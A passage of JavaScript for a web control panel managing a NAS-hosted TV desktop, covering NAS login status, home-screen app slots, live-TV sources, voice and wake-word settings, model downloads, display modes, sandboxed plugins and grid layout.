    $('audio').checked=c.audio==='1';$('rootlogin').checked=c.root_login==='1';
    $('autostart').checked=c.autostart==='1';
    // 息屏时间：配置值可能不在预设选项里（手工改过 conf），先补一个选项再选上，
    // 否则 select 会变成空白，用户以为没存住。
    if($('idleSec')){
      var iv=String(c.screen_idle_sec==null?'600':c.screen_idle_sec), sel=$('idleSec');
      if(!Array.prototype.some.call(sel.options,function(o){return o.value===iv;})){
        var op=document.createElement('option');op.value=iv;op.text=iv+' 秒';sel.add(op);
      }
      sel.value=iv;
    }
    // NAS 账号/密码必须回填：以前完全没回填，保存完再刷新表单是空的，
    // 用户根本看不出到底存没存进去（现象就是「我明明存了，怎么还是打不开应用」）。
    // 账号是用户名，可以明文回填；密码服务端只告诉我们「有没有」，不回传明文。
    if($('nasUser')) $('nasUser').value=c.nas_user||'';
    if($('nasPass')) $('nasPass').placeholder=c.nas_pass_set?'已保存，留空=不修改':'尚未保存';
    applyNasState(c.nas_user||'',!!c.nas_pass_set);
    // 依赖服务开关同样要从配置回填：此前只在保存时收集、加载时不回填，
    // 导致复选框恒为未勾选，点一次「保存配置」就把已开启的设置覆盖成 0。
    $('stopdeps').checked=c.stop_deps==='1';});
}

function applyNasState(user,hasPass){
  var row=$('nasStateRow'),el=$('nasState');
  if(!row||!el) return;
  row.style.display='';
  if(!user&&!hasPass){
    el.textContent='尚未保存账号密码：电视上打开影视 / 相册 / 走统一网关的第三方应用会失败。';
    el.style.color='#c4342b';
  }else if(user&&!hasPass){
    el.textContent='已保存账号 '+user+'，但没有保存密码：请把密码一起填上再保存。';
    el.style.color='#c4342b';
  }else if(user){
    el.textContent='已保存账号：'+user+'（密码已保存，电视上所有应用共用这份凭据）';
    el.style.color='#1a8f4a';
  }else{
    el.textContent='已保存密码，但没有账号：请把账号一起填上再保存。';
    el.style.color='#c4342b';
  }
}
function collect(){return {de:'tv',user:$('user').value.trim(),
  audio:$('audio').checked,root_login:$('rootlogin').checked,
  nas_user:($('nasUser')||{value:''}).value.trim(),nas_pass:($('nasPass')||{value:''}).value,
  autostart:$('autostart').checked,stop_deps:$('stopdeps').checked,
  screen_idle_sec:($('idleSec')||{value:'600'}).value,panel_pwd:$('pwd').value};}

function doing(on){$('btnStart').disabled=on;$('btnStop').disabled=on;}
$('btnStart').onclick=function(){msg('msg','正在开启桌面，请稍候（最长约 2 分钟）...',true);
  doing(true);
  post('/api/desktop',{action:'start'},function(r){
    if(!r.ok){msg('msg',r.error,r.ok);doing(false);}
    setTimeout(refresh,1200);});};
$('btnStop').onclick=function(){msg('msg','正在关闭桌面，请稍候（最长约 2 分钟）...',true);
  doing(true);
  post('/api/desktop',{action:'stop'},function(r){
    if(!r.ok){msg('msg',r.error,r.ok);doing(false);}
    setTimeout(refresh,1200);});};
$('btnAuto').onclick=function(){post('/api/autostart',{},function(r){
  msg('msg',r.ok?'开机自启已切换为 '+r.enabled:(r.error),r.ok);setTimeout(refresh,800);});};
// ---- 电视桌面应用：首页固定 5 格 + 全部应用（第二页）----
var tvApps=[], tvHome=[], tvInstalled=[];
function tvInstByName(n){for(var i=0;i<tvInstalled.length;i++){if(tvInstalled[i].name===n)return tvInstalled[i];}return null;}
function tvInHome(n){return tvHome.indexOf(n)>=0;}
function renderHome(){
  var tb=$('homeSlots'); if(!tb) return; tb.innerHTML='';
  for(var i=0;i<5;i++){
    var tr=document.createElement('tr');
    var td1=document.createElement('td'); td1.textContent='格子 '+(i+1); tr.appendChild(td1);
    var td2=document.createElement('td');
    var sel=document.createElement('select'); sel.style.minWidth='200px';
    var o0=document.createElement('option'); o0.value=''; o0.textContent='（空）'; sel.appendChild(o0);
    tvApps.forEach(function(a){
      var o=document.createElement('option'); o.value=a.name;
      o.textContent=a.name+(a.available===false?'（未安装）':'');
      if(tvHome[i]===a.name) o.selected=true;
      sel.appendChild(o);
    });
    (function(idx){
      sel.onchange=function(){
        var nv=this.value||'', old=tvHome[idx]||'';
        // 选到一个已经占着别的格子的应用 → 两个格子对调，而不是产生重复
        // （后端会去重，重复会导致首页少一格）
        if(nv){
          for(var j=0;j<tvHome.length;j++){
            if(j!==idx && tvHome[j]===nv){ tvHome[j]=old; break; }
          }
        }
        tvHome[idx]=nv;
        renderHome(); renderList(); tvAutoSave();
      };
    })(i);
    td2.appendChild(sel); tr.appendChild(td2);
    tb.appendChild(tr);
  }
}
function renderList(){
  var tb=$('listApps'); if(!tb) return; tb.innerHTML='';
  if(!tvApps.length){
    var tr=document.createElement('tr'); var td=document.createElement('td');
    td.textContent='（还没有应用，从下面选一个加入）'; tr.appendChild(td); tb.appendChild(tr);
    return;
  }
  tvApps.forEach(function(a,i){
    var tr=document.createElement('tr');
    var td1=document.createElement('td'); td1.textContent=a.name; tr.appendChild(td1);
    var td2=document.createElement('td'); td2.className='hint';
    td2.textContent = (a.type === 'native' ? '原生' : '') +
      (tvInHome(a.name) ? (a.type === 'native' ? ' / 首页' : '首页') : '') +
      (a.available === false ? ' · 应用未安装，桌面暂不显示' : '');
    tr.appendChild(td2);
    var td3=document.createElement('td');
    var del=document.createElement('button'); del.className='danger'; del.textContent='删除';
    (function(idx, nm){
      del.onclick=function(){
        tvHome=tvHome.map(function(n){return n===nm?'':n;});
        tvApps.splice(idx,1);
        renderHome(); renderList(); tvAutoSave();
      };
    })(i, a.name);
    td3.appendChild(del); tr.appendChild(td3);
    tb.appendChild(tr);
  });
}
function tvAddNative(name, cmd){
  name = (name || '').trim(); cmd = (cmd || '').trim();
  if(!name || !cmd) return;
  for(var i=0;i<tvApps.length;i++){ if(tvApps[i].name===name) return; }
  tvApps.push({name:name, type:'native', cmd:cmd});
  renderList(); tvAutoSave();
}
if($('natAdd')){
  $('natAdd').onclick=function(){
    tvAddNative($('natName').value, $('natCmd').value);
    if($('natName')) $('natName').value='';
    if($('natCmd')) $('natCmd').value='';
    if($('tvMsg')) msg('tvMsg','已加入列表，点「保存」生效',true);
  };
}
function tvAddByName(name){
  if(!name) return;
  for(var i=0;i<tvApps.length;i++){ if(tvApps[i].name===name) return; }
  var it=tvInstByName(name);
  if(!it) return;
  // 候选是原生应用时只拷 name 就会丢 type/cmd，后端 normalize 直接当废条丢掉，
  // 面板这边却显示「已加入」——真机加红果TV 就卡在这（2026-12-08）。
  var e={name:it.name, icon:it.icon||'', icon_src:it.icon_src||''};
  if(it.type==='native' && it.cmd){ e.type='native'; e.cmd=it.cmd; }
  else { e.url=it.url; }
  tvApps.push(e);
}
if($('tvAdd')) $('tvAdd').onclick=function(){
  var sel=$('addSel'); if(!sel) return;
  tvAddByName(sel.value); renderHome(); renderList();
};
var _tvSaveTimer=null;
function tvAutoSave(){
  if(_tvSaveTimer) clearTimeout(_tvSaveTimer);
  _tvSaveTimer=setTimeout(function(){ tvSave(true); }, 600);
}
function tvSave(silent){
  var home=tvHome.filter(function(n){return !!n;});
  // 防御：历史上闭包 bug 可能把数组写成 6 个，这里裁到 5 格
  home=home.slice(0,5);
  post('/api/tv-apps',{home:home,apps:tvApps},function(r){
    // 用服务端真正写进去的条数：以前显示的是本地数组长度，后端丢掉条目
    // （例如原生候选没了 cmd）时页面仍报「全部应用 7 个」，纯属假成功。
    var saved=(r && typeof r.count==='number')?r.count:tvApps.length;
    var drop=(r.ok && saved!==tvApps.length)?('（提交 '+tvApps.length+' 条，后端只收下 '+saved+' 条）'):'';
    var text=r.ok?('已保存：首页 '+home.length+' 个，全部应用 '+saved+' 个'+drop+(silent?'（电视 3 秒内自动刷新）':'')):(r.error||'保存失败');
    msg('tvMsg', text, r.ok);
    msg('homeMsg', text, r.ok);
  });
}
if($('tvAppSave')) $('tvAppSave').onclick=function(){ tvSave(false); };
if($('homeSave')) $('homeSave').onclick=function(){ tvSave(false); };
function loadInstalled(){
  return fetch('/api/installed-apps',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||!d.ok) return;
      tvInstalled=d.apps||[];
      var sel=$('addSel'); if(!sel) return;
      sel.innerHTML='';
      var known={}; tvApps.forEach(function(a){known[a.name]=1;});
      tvInstalled.forEach(function(a){
        if(known[a.name]) return;
        var o=document.createElement('option'); o.value=a.name;
        o.textContent=a.name+(a.source?('（'+a.source+'）'):'');
        sel.appendChild(o);
      });
    });
}
function tvWarnHtml(w){
  if(!w || !w.needs_nas_login) return '';
  var names = (w.apps||[]).join('、');
  return '<div class="warn" style="margin-bottom:12px">' +
    '<b>这些应用需要在面板里填 NAS 账号才能打开：</b>' + esc(names) +
    '<br><span class="hint">它们是走飞牛统一网关的第三方应用，电视端没有 NAS 会话时点开会显示 invalid token。' +
    '账号在「安装配置 → NAS 账号 / NAS 密码」里，填一次所有应用共用。' +
    ' <a href="javascript:void(0)" id="tvWarnGo" style="color:#2b7de9">去填写</a></span></div>';
}
function applyTvWarn(w){
  var box = $('tvWarn');
  if(!box) return;
  var html = tvWarnHtml(w);
  if(!html){ box.innerHTML=''; return; }
  box.innerHTML = html;
  var go = $('tvWarnGo');
  if(go) go.onclick = function(){
    var u = $('nasUser');
    if(!u) return;
    u.scrollIntoView({block:'center'});
    setTimeout(function(){ u.focus(); }, 150);
  };
}
function loadApps(){
  fetch('/api/tv-apps',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||!d.ok) return;
      tvApps=d.apps||[];
      tvHome=(d.home||[]).slice(0,5);
      while(tvHome.length<5) tvHome.push('');
      renderHome(); renderList();
      applyTvWarn(d.warning);
      return loadInstalled();
    });
}
function loadLive(){
  fetch('/api/live-source',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||!d.ok) return;
      if($('liveSrc')) $('liveSrc').value=d.m3u||'';
      var st;
      if(!d.m3u){ st='未设置（电视上打开「直播」会提示输入源）'; }
      else { st='已保存：'+(d.channels||0)+' 个频道'+(d.updated?('，更新于 '+d.updated):''); }
      if($('liveState')) $('liveState').textContent=st;
    }).catch(function(){});
}
if($('liveSave')){
  $('liveSave').onclick=function(){
    msg('liveMsg','正在拉取校验…',true);
    post('/api/live-source',{m3u:($('liveSrc').value||'').trim()},function(r){
      msg('liveMsg', r.ok?('已保存：'+(r.channels||0)+' 个频道。电视上重新打开「直播」即生效'):r.error, r.ok);
      loadLive();
    });
  };
}
function loadVoice(){
  fetch('/api/voice',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||!d.ok) return;
      if($('voiceOn')) $('voiceOn').checked=!!d.enabled;
      if($('voiceEngine')) $('voiceEngine').value=d.engine||'auto';
      if($('voiceUrl')) $('voiceUrl').value=d.http_url||'';
      if($('voiceModel')) $('voiceModel').value=d.http_model||'';
      if($('voiceLang')) $('voiceLang').value=d.http_language||'';
      if($('voiceCmd')) $('voiceCmd').value=d.command||'';
      if($('voiceVosk')) $('voiceVosk').value=d.vosk_model||'';
      if($('voiceDevice')) $('voiceDevice').value=d.device||'';
      if($('voiceThreshold')) $('voiceThreshold').value=String(d.threshold_db||-38);
      if($('voiceSilence')) $('voiceSilence').value=String(d.silence_ms||1200);
      if($('wakeOn')) $('wakeOn').checked=!!d.wake_enabled;
      if($('wakeWord')) $('wakeWord').value=d.wake_word||'';
      if($('wakeReply')) $('wakeReply').value=d.wake_reply||'';
      if($('wakeAec')) $('wakeAec').checked=d.aec!==false;
      if($('wakeState')) $('wakeState').textContent=d.wake_enabled
        ? ('监听中：说「'+(d.wake_word||'你好飞牛')+'」唤醒' + (d.wake_reply?('，回应「'+d.wake_reply+'」'):'，不回应'))
        : '已关闭';
      if($('voiceKey')) $('voiceKey').placeholder=d.api_key_set?'已保存，留空不修改':'留空 = 不修改';
      var st='未启用';
      if(d.enabled){
        var e=d.engine||'auto';
        var sense='本机 SenseVoice'+(d.sense_ready?'（已下载）':'（未下载，按语音键会回落 Vosk）');
        if(e==='http'||(e==='auto'&&d.http_url)) st='HTTP 识别：'+(d.http_url||'未填地址');
        else if(e==='command'&&d.command) st='本机命令识别';
        else if(e==='sensevoice') st=sense;
        else if(e==='auto'&&d.sense_ready) st=sense;
        else if(e==='vosk'&&d.vosk_model) st='Vosk 本地模型（'+d.vosk_model+'）';
        else if(e==='auto'||e==='vosk') st='本机 Vosk 中文小模型（随包内置，兜底）';
        else st='还没配识别引擎（按语音键会提示未配置）';
      }
      if($('voiceState')) $('voiceState').textContent=st;
      if($('voiceKey')) $('voiceKey').value='';
    }).catch(function(){});
}
function vmMb(n){
  n=Number(n)||0;
  return n>=1024 ? (n/1024).toFixed(1)+'GB' : Math.round(n)+'MB';
}
var VM_TIMER=null, VM_LAST_STATE='';
function vmEngineName(e){
  return ({'http':'HTTP 接口','command':'本机命令','vosk':'Vosk 中文小模型',
    'sensevoice':'SenseVoice','auto':'自动','mock':'联调'})[e]||(e||'-');
}
function vmRender(d){
  var items=d.items||[], html='';
  items.forEach(function(it){
    var badge, acts='';
    if(it.id==='vosk'){
      badge = it.installed ? '<span class="badge b-on">已安装 · 随包</span>'
                           : '<span class="badge b-off">磁盘上找不到</span>';
      if(d.engine!=='vosk') acts+='<button class="ghost" onclick="vmUse(&#39;vosk&#39;)">切到 Vosk</button>';
    }else{
      if(!it.installed) badge='<span class="badge b-off">未安装</span>';
      else if(it.verified) badge='<span class="badge b-on">已安装 · 校验通过</span>';
      else badge='<span class="badge b-busy">已安装 · 待校验</span>';
      if(!it.installed){
        acts+='<button onclick="vmDownload(&#39;sensevoice&#39;)">下载 '+vmMb(it.download_mb)+'</button>';
      }else{
        if(d.engine!=='sensevoice') acts+='<button onclick="vmUse(&#39;sensevoice&#39;)">切到 SenseVoice</button>';
        acts+='<button class="ghost" onclick="vmVerify(&#39;sensevoice&#39;)">重新校验</button>';
        acts+='<button class="ghost" onclick="vmDelete(&#39;sensevoice&#39;)">删除</button>';
      }
    }
    var when = (it.verified_at && it.id==='sensevoice') ? ('校验时间：'+it.verified_at) : '';
    html+='<div style="border-bottom:1px solid #eee;padding:10px 0">'
      +'<div style="display:flex;gap:12px;align-items:center;flex-wrap:wrap">'
      +'<b>'+esc(it.name)+'</b><span class="sub">占用 '+vmMb(it.size_mb)+'</span>'
      +badge+'<span style="flex:1"></span>'+acts+'</div>'
      +'<div class="hint">'+esc(it.desc)+'</div>'
      +'<div class="sub">目录：'+esc(it.path)+(when?('　'+esc(when)):'')+'</div></div>';
  });
  html+='<div class="sub" style="margin-top:10px">当前引擎：<b>'+esc(vmEngineName(d.effective))+'</b>'
       +'　磁盘剩余 '+vmMb(d.free_mb)+'　下载源：hf-mirror.com / pypi.org</div>';
  if($('vmList')) $('vmList').innerHTML=html;
  if($('vmThreads')&&d.threads) $('vmThreads').value=String(d.threads);
}
function loadModels(){
  fetch('/api/voice-models',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||!d.ok){ return; }
      vmRender(d);
      if(d.job&&d.job.running) vmPollStart();
    }).catch(function(){});
}
function vmAct(path,body){
  post(path,body||{},function(r){
    if(!r.ok){ msg('vmMsg', r.error||'操作失败', false); loadModels(); return; }
    msg('vmMsg','任务已开始…',true); loadModels(); vmPollStart();
  });
}
function vmDownload(id){
  if(!confirm('下载 SenseVoice 约 253MB（模型 239MB + 推理库 14MB），期间电视语音仍可用 Vosk。开始下载？')) return;
  vmAct('/api/voice-models/download',{id:id});
}
function vmVerify(id){ vmAct('/api/voice-models/verify',{id:id}); }
function vmDelete(id){
  if(!confirm('删除已下载的 SenseVoice 模型与推理库？当前引擎会自动回落到 Vosk。')) return;
  vmAct('/api/voice-models/delete',{id:id});
}
function vmUse(engine){ vmAct('/api/voice-models/use',{engine:engine}); }
function vmPollStart(){
  if(VM_TIMER) return;
  vmPoll();
  VM_TIMER=setInterval(vmPoll,1000);
}
function vmPollStop(){ if(VM_TIMER){clearInterval(VM_TIMER);VM_TIMER=null;} }
function vmPoll(){
  fetch('/api/voice-models/progress',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      var j=(d&&d.job)||{};
      if(j.running){
        VM_LAST_STATE=j.state;
        if($('vmProgRow')) $('vmProgRow').style.display='flex';
        if($('vmBar')) $('vmBar').style.width=(j.pct||0)+'%';
        var sp=j.speed?((j.speed/1048576).toFixed(2)+' MB/s'):'';
        if($('vmPct')) $('vmPct').textContent=(j.pct||0)+'%　'+(j.step||'')+(sp?('　'+sp):'');
        return;
      }
      vmPollStop();
      if($('vmProgRow')) $('vmProgRow').style.display='none';
      if(j.state==='done'&&VM_LAST_STATE!=='done'){
        msg('vmMsg', j.step||'完成', true); loadModels(); loadVoice();
      }else if(j.state==='error'&&VM_LAST_STATE!=='error'){
        msg('vmMsg', j.error||'失败', false); loadModels();
      }else if(j.state==='cancelled'&&VM_LAST_STATE!=='cancelled'){
        msg('vmMsg','已取消', false); loadModels();
      }
      VM_LAST_STATE=j.state;
    }).catch(function(){});
}
if($('vmCancel')){
  $('vmCancel').onclick=function(){ post('/api/voice-models/cancel',{},function(){ loadModels(); }); };
}
if($('vmSaveThreads')){
  $('vmSaveThreads').onclick=function(){
    var n=parseInt($('vmThreads').value,10);
    if(!n||n<1||n>8){ msg('vmMsg','线程数要在 1~8 之间', false); return; }
    post('/api/voice',{sense_threads:n},function(r){
      msg('vmMsg', r.ok?'已保存，下一次识别生效':'保存失败：'+(r.error||''), r.ok);
    });
  };
}
if($('voiceSave')){
  $('voiceSave').onclick=function(){
    var body={enabled:!!$('voiceOn').checked, engine:$('voiceEngine').value,
      http_url:($('voiceUrl').value||'').trim(), http_model:($('voiceModel').value||'').trim(),
      http_language:($('voiceLang').value||'').trim(), command:($('voiceCmd').value||'').trim(),
      vosk_model:($('voiceVosk').value||'').trim(), device:($('voiceDevice').value||'').trim(),
      threshold_db:parseInt($('voiceThreshold').value,10), silence_ms:parseInt($('voiceSilence').value,10)};
    var key=($('voiceKey').value||'').trim();
    if(key) body.http_api_key=key;
    msg('voiceMsg','正在保存…',true);
    post('/api/voice',body,function(r){
      msg('voiceMsg', r.ok?'语音设置已保存，电视上按语音键即生效。':r.error, r.ok);
      if(r.ok) loadVoice();
    });
  };
}
if($('wakeSave')){
  $('wakeSave').onclick=function(){
    var body={wake_enabled:!!$('wakeOn').checked,
      wake_word:($('wakeWord').value||'').trim(),
      wake_reply:($('wakeReply').value||'').trim(),
      aec:!!$('wakeAec').checked};
    msg('wakeMsg','正在保存…',true);
    post('/api/voice',body,function(r){
      msg('wakeMsg', r.ok?'唤醒设置已保存，15 秒内电视端自动生效（不用重启桌面）。':r.error, r.ok);
      if(r.ok) loadVoice();
    });
  };
}
function dpFill(d){
  var cur=$('dpCur'), sel=$('dpMode');
  if(!d||!d.ok){
    if(cur){cur.className='badge b-off';cur.textContent=d&&d.error?d.error:'不可用';}
    if(sel) sel.innerHTML='';
    return;
  }
  var curTxt=(d.current?d.current:'-')+(d.rate?('@'+d.rate+'Hz'):'');
  if(cur){cur.className='badge b-on';cur.textContent=curTxt;}
  if($('dpAuto')) $('dpAuto').textContent='自动会选：'+(d.auto||'（无合适档位）')+'　输出 '+d.output;
  if(!sel) return;
  var opts=[['auto','自动（推荐）']];
  (d.modes||[]).forEach(function(m){
    if(!m.wide) return;                       // 4:3 档位不列，选了会变形
    var rs=(m.rates||[]).filter(function(h){return h>=50;});
    if(!rs.length) rs=m.rates||[];
    rs.forEach(function(h){opts.push([m.res+'@'+h, m.res+' @ '+h+'Hz']);});
  });
  opts.push(['off','不调整（保持当前）']);
  var keep=d.want||'auto';
  var html='';
  var hit=false;
  opts.forEach(function(o){
    var selAttr='';
    if(String(o[0])===String(keep)){selAttr=' selected';hit=true;}
    html+='<option value="'+esc(o[0])+'"'+selAttr+'>'+esc(o[1])+'</option>';
  });
  if(!hit) html='<option value="'+esc(keep)+'">当前设置：'+esc(keep)+'</option>'+html;
  sel.innerHTML=html;
}
function loadDisplay(){
  fetch('/api/display',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(dpFill).catch(function(){});
}
if($('dpSave')){
  $('dpSave').onclick=function(){
    var v=$('dpMode')?$('dpMode').value:'auto';
    msg('dpMsg','正在切换…',true);
    post('/api/display',{mode:v},function(r){
      if(!r.ok){ msg('dpMsg', r.error||'切换失败', false); return; }
      dpFill(r);
      if(r.warn){ msg('dpMsg', r.warn, false); return; }
      msg('dpMsg','已切到 '+(r.current||'?')+(r.rate?('@'+r.rate+'Hz'):'')+'，下次启动桌面仍按这个设置。',true);
    });
  };
}
// ---------------- 插件 ----------------
function plState(st){
  var box=$('plList'); if(!box) return;
  if(!st || !st.ok){
    box.innerHTML='<div class="warn">'+(st&&st.error?esc(st.error):'插件不可用')+'</div>';
    return;
  }
  var ps=st.plugins||[];
  // 2.7.83：没有插件隔离（bwrap）就不允许启用/安装。这里把原因写在页面上，
  // 否则用户只会看到「已启用」的插件在电视上永远不出现。
  var warn='';
  if(st.sandbox && st.sandbox.ok===false){
    warn='<div class="warn">这台机器不支持插件隔离（'+
      esc(st.sandbox.reason||'bwrap 不可用')+
      '），插件已停用：启用和上传都会被拒绝。需要系统允许非特权用户命名空间（bwrap）。</div>';
  }
  if(!ps.length){
    box.innerHTML=warn+'<div class="hint">还没装插件。上传一个 .py（单文件插件）试试，或者先用官方示例「天气」。</div>';
    return;
  }
  var html=warn+'<table style="width:100%;border-collapse:collapse">'+
    '<tr><th align="left">插件</th><th align="left">版本</th><th align="left">磁贴</th><th align="left">状态</th><th align="left">操作</th></tr>';
  ps.forEach(function(p){
    var sz=(p.size&&p.size.length===2)?(p.size[0]+'×'+p.size[1]):'1×1';
    // 宠物不占首页格子：别再显示「1×1 格」，不然面板看着像装了个坏磁贴
    var tile=(p.kind==='pet')?'桌面宠物 · 不占格':(sz+' 格 · '+p.layout);
    // 内置插件不给「卸载」：源码在包里，卸载下次升级又会被补回来，只会让
    // 面板和用户在「删了怎么又有了」上绕圈。要它不上桌面就「停用」。
    var ops='<button class="ghost" data-pl="'+(p.enabled?'disable':'enable')+'" data-id="'+esc(p.id)+'">'+
        (p.enabled?'停用':'启用')+'</button>';
    if(!p.builtin){
      ops+=' <button class="ghost" data-pl="uninstall" data-id="'+esc(p.id)+'">卸载</button>';
    }
    html+='<tr style="border-top:1px solid #2a3242">'+
      '<td><b>'+esc(p.name)+'</b>'+(p.builtin?' <span class="hint">内置</span>':'')+
        '<br><span class="hint">'+esc(p.desc||p.id)+'</span></td>'+
      '<td>'+esc(p.version||'-')+'</td>'+
      '<td>'+esc(tile)+(p.has_pages?'<br><span class="hint">带页面</span>':'')+'</td>'+
      '<td>'+(p.enabled?'<span class="ok">已启用</span>':'<span class="hint">已关闭</span>')+'</td>'+
      '<td>'+ops+'</td>'+
      '</tr>';
  });
  html+='</table><p class="hint">停用=桌面不显示（数据保留）；卸载=删掉插件目录，数据默认保留。内置插件只能停用。</p>';
  box.innerHTML=html;
  var bs=box.querySelectorAll('button[data-pl]');
  for(var i=0;i<bs.length;i++){
    bs[i].onclick=function(){
      var act=this.getAttribute('data-pl'), id=this.getAttribute('data-id');
      if(act==='uninstall' && !confirm('确定卸载 '+id+'？')) return;
      msg('plMsg','正在'+({enable:'启用',disable:'停用',uninstall:'卸载'}[act]||act)+'…',true);
      post('/api/tv-plugins',{action:act,id:id},function(r){
        msg('plMsg', r.ok?('已'+({enable:'启用',disable:'停用',uninstall:'卸载'}[act]||act)):r.error, r.ok);
        if(r.ok && r.state) plState(r.state); else loadPlugins();
        if(r.ok) loadApps();
      });
    };
  }
}
function loadPlugins(){
  // 以前 catch 里什么都不做：接口一挂，列表就永远停在那句静态「读取中…」，
  // 用户分不清是没插件还是坏了（真机反馈过）。现在超时/失败都给可见文案。
  var box=$('plList');
  var settled=false;
  var timer=setTimeout(function(){
    if(settled) return;
    settled=true;
    if(box) box.innerHTML='<div class="warn">插件列表读取超时（8 秒没响应），刷新页面重试；仍不行看面板日志</div>';
  },8000);
  fetch('/api/tv-plugins',{credentials:'same-origin'}).then(function(r){
    if(!r.ok) throw new Error('HTTP '+r.status);
    return r.json();
  }).then(function(d){
    if(settled) return;
    settled=true; clearTimeout(timer); plState(d);
  }).catch(function(e){
    if(settled) return;
    settled=true; clearTimeout(timer);
    if(box) box.innerHTML='<div class="warn">插件列表读取失败：'+
      esc((e&&e.message)?e.message:e)+'</div>';
  });
}
if($('plUpload')){
  $('plUpload').onclick=function(){
    var f=$('plFile').files[0];
    if(!f){ msg('plMsg','先选一个插件包',false); return; }
    if(f.size>16*1024*1024){ msg('plMsg','包太大（上限 16MB）',false); return; }
    msg('plMsg','上传中：'+f.name+'（'+Math.round(f.size/1024)+' KB）',true);
    var ct=/\\.py$/i.test(f.name)?'application/octet-stream':'application/zip';
    fetch('/api/tv-plugins/upload',{method:'POST',credentials:'same-origin',
      headers:{'Content-Type':ct},body:f})
      .then(function(r){return r.json();})
      .then(function(r){
        msg('plMsg', r.ok?('安装成功'+(r.output?('：'+r.output):'')):('安装失败：'+(r.error||'')), r.ok);
        if(r.ok){ $('plFile').value=''; plState(r.state); loadApps(); }
      })
      .catch(function(e){ msg('plMsg','上传失败：'+e,false); });
  };
}

// ---------------- 首页 5×4 网格：拖动摆位置 ----------------
var LAYOUT=null;
function lyRender(st){
  var box=$('lyGrid'); if(!box) return;
  box.setAttribute('data-rendered','1');
  LAYOUT=st||null;
  if(!st||!st.ok){
    box.innerHTML='<div class="hint" style="padding:12px">'+(st&&st.error?esc(st.error):'布局不可用')+'</div>';
    return;
  }
  var cols=st.cols||5, rows=st.rows||4;
  var html='<div class="ly-cells">';
  for(var i=0;i<cols*rows;i++) html+='<div class="ly-cell"></div>';
  html+='</div>';
  box.innerHTML=html;
  (st.items||[]).forEach(function(it){ box.appendChild(lyTile(it,cols,rows)); });
}
function lyReset(){
  if(!confirm('把所有卡片恢复成默认排法？钉住的位置会全部清掉。')) return;
  msg('lyMsg','正在恢复默认布局…',true);
  post('/api/tv-layout',{reset:true},function(r){
    if(r.ok){
      msg('lyMsg','已恢复默认布局'+(r.cleared?('（清掉 '+r.cleared+' 个钉住的位置）'):'')+'，电视端 3 秒内跟随',true);
      lyRender(r.state);
    }else{
      msg('lyMsg',(r.error||'恢复失败'),false);
      lyRender(r.state||LAYOUT);
    }
  });
}
function lyTile(it,cols,rows){
  var d=document.createElement('div');
  d.className='ly-tile'+(it.type==='plugin'?' plugin':'');
  d.setAttribute('data-key',it.key);
  d.style.left=(it.pos[0]/cols*100)+'%';
  d.style.top=(it.pos[1]/rows*100)+'%';
  d.style.width=(it.size[0]/cols*100)+'%';
  d.style.height=(it.size[1]/rows*100)+'%';
  d.innerHTML='<div class="ly-in"><b>'+esc(it.name)+'</b><span>'+it.size[0]+'×'+it.size[1]+
    (it.type==='plugin'?' 格 · 插件':' 格')+'</span></div>';
  d.addEventListener('pointerdown',function(ev){ lyDrag(ev,d,it,cols,rows); });
  return d;
}
function lyDrag(ev,tile,it,cols,rows){
  if(ev.button!==undefined && ev.button!==0) return;
  ev.preventDefault();
  var box=$('lyGrid'), rect=box.getBoundingClientRect();
  var startX=ev.clientX, startY=ev.clientY, moved=false;
  var baseL=it.pos[0]/cols*100, baseT=it.pos[1]/rows*100;
  tile.classList.add('drag');
  try{ tile.setPointerCapture(ev.pointerId); }catch(e){}
  function onMove(e){
    if(Math.abs(e.clientX-startX)>3||Math.abs(e.clientY-startY)>3) moved=true;
    tile.style.left=(baseL+(e.clientX-startX)/rect.width*100)+'%';
    tile.style.top=(baseT+(e.clientY-startY)/rect.height*100)+'%';
  }
  function onUp(){
    tile.removeEventListener('pointermove',onMove);
    tile.removeEventListener('pointerup',onUp);
    tile.removeEventListener('pointercancel',onUp);
    tile.classList.remove('drag');
    var px=parseFloat(tile.style.left)/100*cols, py=parseFloat(tile.style.top)/100*rows;
    var nx=Math.max(0,Math.min(cols-it.size[0],Math.round(px)));
    var ny=Math.max(0,Math.min(rows-it.size[1],Math.round(py)));
    tile.style.left=(nx/cols*100)+'%'; tile.style.top=(ny/rows*100)+'%';
    if(!moved || (nx===it.pos[0]&&ny===it.pos[1])) return;
    msg('lyMsg','正在保存位置…',true);
    post('/api/tv-layout',{key:it.key,pos:[nx,ny]},function(r){
      if(r.ok){
        msg('lyMsg','已保存：'+it.name+' → 第 '+(ny+1)+' 排 第 '+(nx+1)+' 列（电视 3 秒内跟随）',true);
        lyRender(r.state);
      }else{
        msg('lyMsg',(r.error||'不能放在这里'),false);
        lyRender(r.state||LAYOUT);      // 回滚成服务端的真实位置
      }
    });
  }
  tile.addEventListener('pointermove',onMove);
  tile.addEventListener('pointerup',onUp);
  tile.addEventListener('pointercancel',onUp);
}
function loadLayout(){
  // 首次装机时面板可能先于应用清单就绪：/api/tv-layout 会老实回
  // {ok:true, items:[]}，既没 error 也没异常，所以以前既不重试也不报错——
  // 网格永远是 20 个空格子，用户以为「首页布局卡在读取中」（真机反馈过）。
  // 现在空数据也退避重试，最多 5 次；仍空就给明确文案，不再装作正常。
  var settled=false, tries=0, MAX=5;
  var timer=setTimeout(function(){
    if(settled) return;
    settled=true;
    lyRender({ok:false,error:'布局读取超时（8 秒没响应），请刷新页面；仍不行就看面板日志'});
  },8000);
  function done(st){ settled=true; clearTimeout(timer); lyRender(st); }
  function again(delay){
    if(settled) return;
    setTimeout(function(){ if(!settled) attempt(); }, delay);
  }
  function attempt(){
    tries++;
    fetch('/api/tv-layout',{credentials:'same-origin'}).then(function(r){
      if(!r.ok) throw new Error('HTTP '+r.status);
      return r.json();
    }).then(function(st){
      if(settled) return;
      if(st && st.ok && (st.items||[]).length){ done(st); return; }
      if(tries<MAX){ again(300*tries); return; }
      if(st && st.ok){
        done({ok:true,cols:st.cols,rows:st.rows,items:st.items||[]});
        msg('lyMsg','首页还是空的：应用清单没读到，点上面「恢复默认布局」重建一下',false);
        return;
      }
